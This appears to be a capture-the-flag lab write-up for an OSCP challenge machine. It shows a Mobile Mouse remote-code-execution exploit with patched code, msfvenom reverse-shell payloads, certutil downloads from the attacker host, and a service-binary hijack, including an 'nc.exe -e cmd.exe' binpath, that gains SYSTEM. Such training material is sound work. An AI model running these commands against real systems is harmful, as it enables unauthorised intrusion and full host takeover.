## Initial Foothold

Port scan `192.168.139.155`
```
PORT      STATE SERVICE    VERSION
80/tcp    open  http       Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
5986/tcp  open  wsmans?
7680/tcp  open  pando-pub?
9099/tcp  open  unknown
9999/tcp  open  abyss?
35913/tcp open  unknown
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

```
Ports
- 80 - default page with nothing on feroxbuster
- 9099 webpage said something about hosting a server that is reachable. Google for port 9099, 9999 and 35913. We found an exploit related to Mobile Mouse 3.6.0.4 - Remote Code Execution (RCE)

We found 
https://github.com/CSpanias/mobile-mouse-rce/blob/main/README.md
This exploit sadly did not work.

We instead used https://www.exploit-db.com/exploits/51010 but we had to change alot of lines as the exploit is badly coded.

```
#line 41-42 suppoded to be in a single line. Add r infront of f
download_string = rf"curl http://{lhost}:8080/{command_shell} -o c:\Windows\Temp\{command_shell}".encode('utf-8')

#line 55 Add r infront of f 
shell_string = rf"c:\Windows\Temp\{command_shell}".encode('utf-8')
```
**Why the `r` matters**
In a plain string, `\T` and `\W` aren't valid escapes, so modern Python throws a `SyntaxWarning`, and you're one typo away from a real bug (e.g. if a path segment started with `\t` you'd silently get a tab character). The `r` prefix makes every backslash literal, which is exactly what you want for a Windows path. The `f` still does the `{command_shell}` substitution normally — raw and f-string combine fine.

msfvenom the payload and host it on port 8080 as the python code is pulling the download from that port.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/pascha]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.167 LPORT=9099 -f exe -o payload.exe
──(kali㉿kali)-[~/offsec/challengelab/OSCPC/pascha]
└─$ python -m http.server 8080
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
192.168.139.155 - - [11/Dec/2026 10:50:21] "GET /payload.exe HTTP/1.1" 200 -

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/pascha]
└─$ python3 51010.py --target 192.168.139.155 --lhost 192.168.45.167 --file payload.exe
Executing The Command Shell...
 Take The Rose
```

Obtain a shell.

### Alternative:
[https://github.com/lof1sec/mobile_mouse_rce/blob/main/mobile_mouse_rce.py](https://github.com/lof1sec/mobile_mouse_rce/blob/main/mobile_mouse_rce.py)):  
python3 mobile_mouse_rce.py --target 192.168.237.155 --lhost 192.168.45.232 --file whatever.exe  

## Privesc

```
C:\Windows\Temp>whoami /all
whoami /all

USER INFORMATION
----------------

User Name SID                                          
========= =============================================
oscp\tim  S-1-5-21-2305088752-2416713106-399288169-1002


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes                                        
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                                    


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State   
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled 
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled
```

```
PS C:\Users\Tim\Desktop> cmd /c "for %A in ('%path:;=';'%') do @( cmd.exe /c icacls `"%~A`" 2>nul | findstr /i `"(F`) `(M`) `(W`) :\`" | findstr /i `":\\ everyone authenticated users todos %username%`" && echo. )"
cmd /c "for %A in ('%path:;=';'%') do @( cmd.exe /c icacls `"%~A`" 2>nul | findstr /i `"(F`) `(M`) `(W`) :\`" | findstr /i `":\\ everyone authenticated users todos %username%`" && echo. )"
PS C:\Users\Tim\Desktop> Get-WmiObject -Class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where-Object {$_.PathName -notlike 'C:\Windows*' -and $_.PathName -notlike ''} | Select-Object Name,DisplayName,StartMode,PathName
Get-WmiObject -Class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where-Object {$_.PathName -notlike 'C:\Windows*' -and $_.PathName -notlike ''} | Select-Object Name,DisplayName,StartMode,PathName

Name                          DisplayName                                                      StartMode PathName      
----                          -----------                                                      --------- --------      
BalloonService                BalloonService                                                   Auto      "C:\Program...
Bonjour Service               Bonjour Service                                                  Auto      "C:\Program...
cloudbase-init                cloudbase-init                                                   Auto      "C:\Program...
edgeupdate                    Microsoft Edge Update Service (edgeupdate)                       Auto      "C:\Program...
edgeupdatem                   Microsoft Edge Update Service (edgeupdatem)                      Manual    "C:\Program...
GPGOrchestrator               GPG Orchestrator                                                 Auto      "C:\Program...
MariaDB-GPG                   MariaDB-GPG                                                      Auto      "C:\Program...
MDCoreSvc                     Microsoft Defender Core Service                                  Auto      "C:\Program...
MicrosoftEdgeElevationService Microsoft Edge Elevation Service (MicrosoftEdgeElevationService) Manual    "C:\Program...
QEMU-GA                       QEMU Guest Agent                                                 Auto      "C:\Program...
Sense                         Windows Defender Advanced Threat Protection Service              Manual    "C:\Program...
spice-agent                   Spice Agent                                                      Auto      "C:\Program...
uhssvc                        Microsoft Update Health Service                                  Disabled  "C:\Program...
VGAuthService                 VMware Alias Manager and Ticket Service                          Auto      "C:\Program...
VirtioFsSvc                   VirtIO-FS Service                                                Manual    "C:\Program...
VMTools                       VMware Tools                                                     Auto      "C:\Program...
wbengine                      Block Level Backup Engine Service                                Manual    "C:\Windows...
WdNisSvc                      Microsoft Defender Antivirus Network Inspection Service          Manual    "C:\Program...
WinDefend                     Microsoft Defender Antivirus Service                             Auto      "C:\Program...
WMPNetworkSvc                 Windows Media Player Network Sharing Service                     Manual    "C:\Program...
MicrosoftCopilotElevationS... Microsoft Copilot Elevation Service (MicrosoftCopilotElevatio... Manual    "C:\Program...


PS C:\Users\Tim\Desktop> Get-Service | ForEach-Object {
try {
$originalDisplayName = $_.DisplayName
Set-Service -Name $_.Name -DisplayName $originalDisplayName -ErrorAction Stop
Write-Host "MODIFIABLE: $($_.Name) - $($_.DisplayName)" -ForegroundColor Red
}
catch {
# Service is not modifiable
}
}
Get-Service | ForEach-Object {
>> try {
>> $originalDisplayName = $_.DisplayName
>> Set-Service -Name $_.Name -DisplayName $originalDisplayName -ErrorAction Stop
>> Write-Host "MODIFIABLE: $($_.Name) - $($_.DisplayName)" -ForegroundColor Red
>> }
>> catch {
>> # Service is not modifiable
>> }
>> }
>> 

MODIFIABLE: GPGOrchestrator - GPG Orchestrator
```

**Genuine default Windows folders** (ignore these):  
Common Files, Internet Explorer, Microsoft, Microsoft Update Health Tools, ModifiableWindowsApps (scary name, but it's a standard Windows folder), MSBuild, Reference Assemblies, all the `Windows *` folders, WindowsPowerShell.

**Virtualization / cloud plumbing** (expected on a lab VM, not your vector):  
Cloudbase Solutions (cloudbase-init), Qemu-ga, Red Hat, Spice Agent, Virtio-Win, VMware. These are just the hypervisor's guest tools — you saw their services earlier (QEMU-GA, spice-agent, VGAuthService, etc.). Bonjour / Bonjour Print Services is third-party (Apple), but it's not GPG-related, so treat it as a distractor unless everything else dead-ends.

We look deeper in GPGOrchestrator with sc
```
PS C:\> sc.exe qc GPGOrchestrator
sc.exe qc GPGOrchestrator
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: GPGOrchestrator
        TYPE               : 10  WIN32_OWN_PROCESS 
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : "C:\Program Files\MilleGPG5\GPGService.exe"
        LOAD_ORDER_GROUP   : 
        TAG                : 0
        DISPLAY_NAME       : GPG Orchestrator
        DEPENDENCIES       : 
        SERVICE_START_NAME : LocalSystem
```
`SERVICE_START_NAME` is the field that tells you which account the service logs on as when it runs. **`LocalSystem` _is_ `NT AUTHORITY\SYSTEM`** — same account, two names. "LocalSystem" is the label used in service configuration; the token the process actually receives is SYSTEM. So whatever binary that service launches runs as SYSTEM.

Go into MilleGPG5
```
PS C:\Program Files> cd MilleGPG5
cd MilleGPG5
PS C:\Program Files\MilleGPG5> ls
ls


    Directory: C:\Program Files\MilleGPG5


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----        11/14/2022   2:55 AM                k-platform                                                           
d-----        11/14/2022   4:04 AM                log                                                                  
d-----        11/14/2022   2:52 AM                MariaDB                                                              
d-----        11/14/2022   2:53 AM                plugin                                                               
-a----         10/6/2022   7:39 AM       10022912 Analisi.dll                                                          
-a----         7/28/2022   3:00 AM       10898176 Engine.dll                                                           
-a----         10/6/2022   7:39 AM        5125504 GPGConnector.exe                                                     
-a----         10/6/2022   7:39 AM       13635968 GPGNetwork.exe                                                       
-a----         3/24/2021   3:33 AM       11227552 GPGService.exe                                                       
-a----         10/6/2022   7:39 AM        9432064 InvioCloud.dll                                                       
-a----         10/6/2022   7:39 AM        9371136 InvioNetwork.dll                                                     
-a----         10/6/2022   7:39 AM       18179968 MilleGPG5.exe                                                        
-a----         10/6/2022   7:39 AM       13364608 MilleGPG5Patient.exe                                                 
-a----         10/6/2022   7:39 AM       67031040 Sincro.dll                                                           
-a----          3/5/2020   5:49 AM       12297456 TeamViewerQS.exe                                                     
-a----        11/14/2022   2:57 AM          78350 Uninstall.exe  
```

We identify that we have the authority to modify this service.exe so we just need to replace it with our own. Also make sure the stop the service.
```
PS C:\icacls "C:\Program Files\MilleGPG5\GPGService.exe"
icacls "C:\Program Files\MilleGPG5\GPGService.exe"
C:\Program Files\MilleGPG5\GPGService.exe BUILTIN\Users:(R)
                                          BUILTIN\Users:(I)(M)
                                          NT AUTHORITY\SYSTEM:(I)(F)
                                          BUILTIN\Administrators:(I)(F)
                                          APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(I)(RX)
                                          APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(I)(RX)

PS C:\Program Files\MilleGPG5> sc.exe stop GPGOrchestrator
```

```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/pascha]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.167 LPORT=9999 -f exe -o GPGService.exe.exe
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPC/pascha]
└─$ python -m http.server 80                                                                                      
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
192.168.139.155 - - [11/Dec/2026 11:33:49] "GET /GPGService.exe HTTP/1.1" 200 -
```

We get the exe replacement from our kali host and start the service to catch an nt authority shell.
```
certutil -urlcache -f http://192.168.45.167/GPGService.exe GPGService.exe
PS C:\Program Files\MilleGPG5> sc.exe start GPGOrchestrator
```

### Alternative
**Download nc file:**
```
c:\Windows\Temp>certutil -urlcache -split -f http://192.168.45.233/nc.exe c:\windows\temp\nc.exe
```
**Reconfigure service:**
```
sc config GPGOrchestrator binpath= "C:\Windows\Temp\nc.exe -e cmd.exe 192.168.45.167 9999"
```
**Restart service:**
```
net stop GPGOrchestrator
net start GPGOrchestrator
```
### Notes
This is the file-level ACL for the service binary, and it confirms you can overwrite it. Here's the decode:

**The notation:**

- `(R)` = Read
- `(M)` = Modify (read + **write** + delete)
- `(F)` = Full control
- `(RX)` = Read & execute
- `(I)` = Inherited (comes from the parent folder, not set on the file directly)

**Your two Users lines:**

```
BUILTIN\Users:(R)        ← explicit (no "I") — someone set the file itself to Read-only for Users
BUILTIN\Users:(I)(M)     ← inherited from the folder's (OI)(CI)(M) — grants Modify
```

Here's the key thing: those are **both "allow" entries, so they accumulate**. Windows takes the _union_ of all allow rights for a principal. The explicit `(R)` doesn't deny anything — it just adds Read — and the inherited `(M)` adds Modify. Net effective permission for Users = **Modify**.

**Bottom line: Tim can overwrite `GPGService.exe`.** The service-binary hijack is confirmed at the file level too, not just the folder.

What's interesting here (worth a line in your notes): someone clearly _tried_ to lock this binary down with that explicit Read-only ACE on the file. But because the parent folder hands out Modify with inheritance enabled `(OI)(CI)`, that inherited Modify flows onto the file and overrides the intent. An explicit allow and an inherited allow don't conflict — they stack. If they'd actually wanted to protect it, they'd have needed an explicit **Deny-Write**, which isn't there. Classic misconfiguration, and exactly the kind of subtlety the exam likes.

So you've now confirmed the full chain:

- Service runs as **LocalSystem** ✓
- Service config is **modifiable** (binPath option) ✓
- Folder is **writable** by Users ✓
- Service **binary** is writable by Users ✓

Any of the three vectors will land you SYSTEM. The binary-replacement path you settled on is solid — go ahead with the stop → back up → overwrite → start sequence we talked through. Shout if any step throws an error.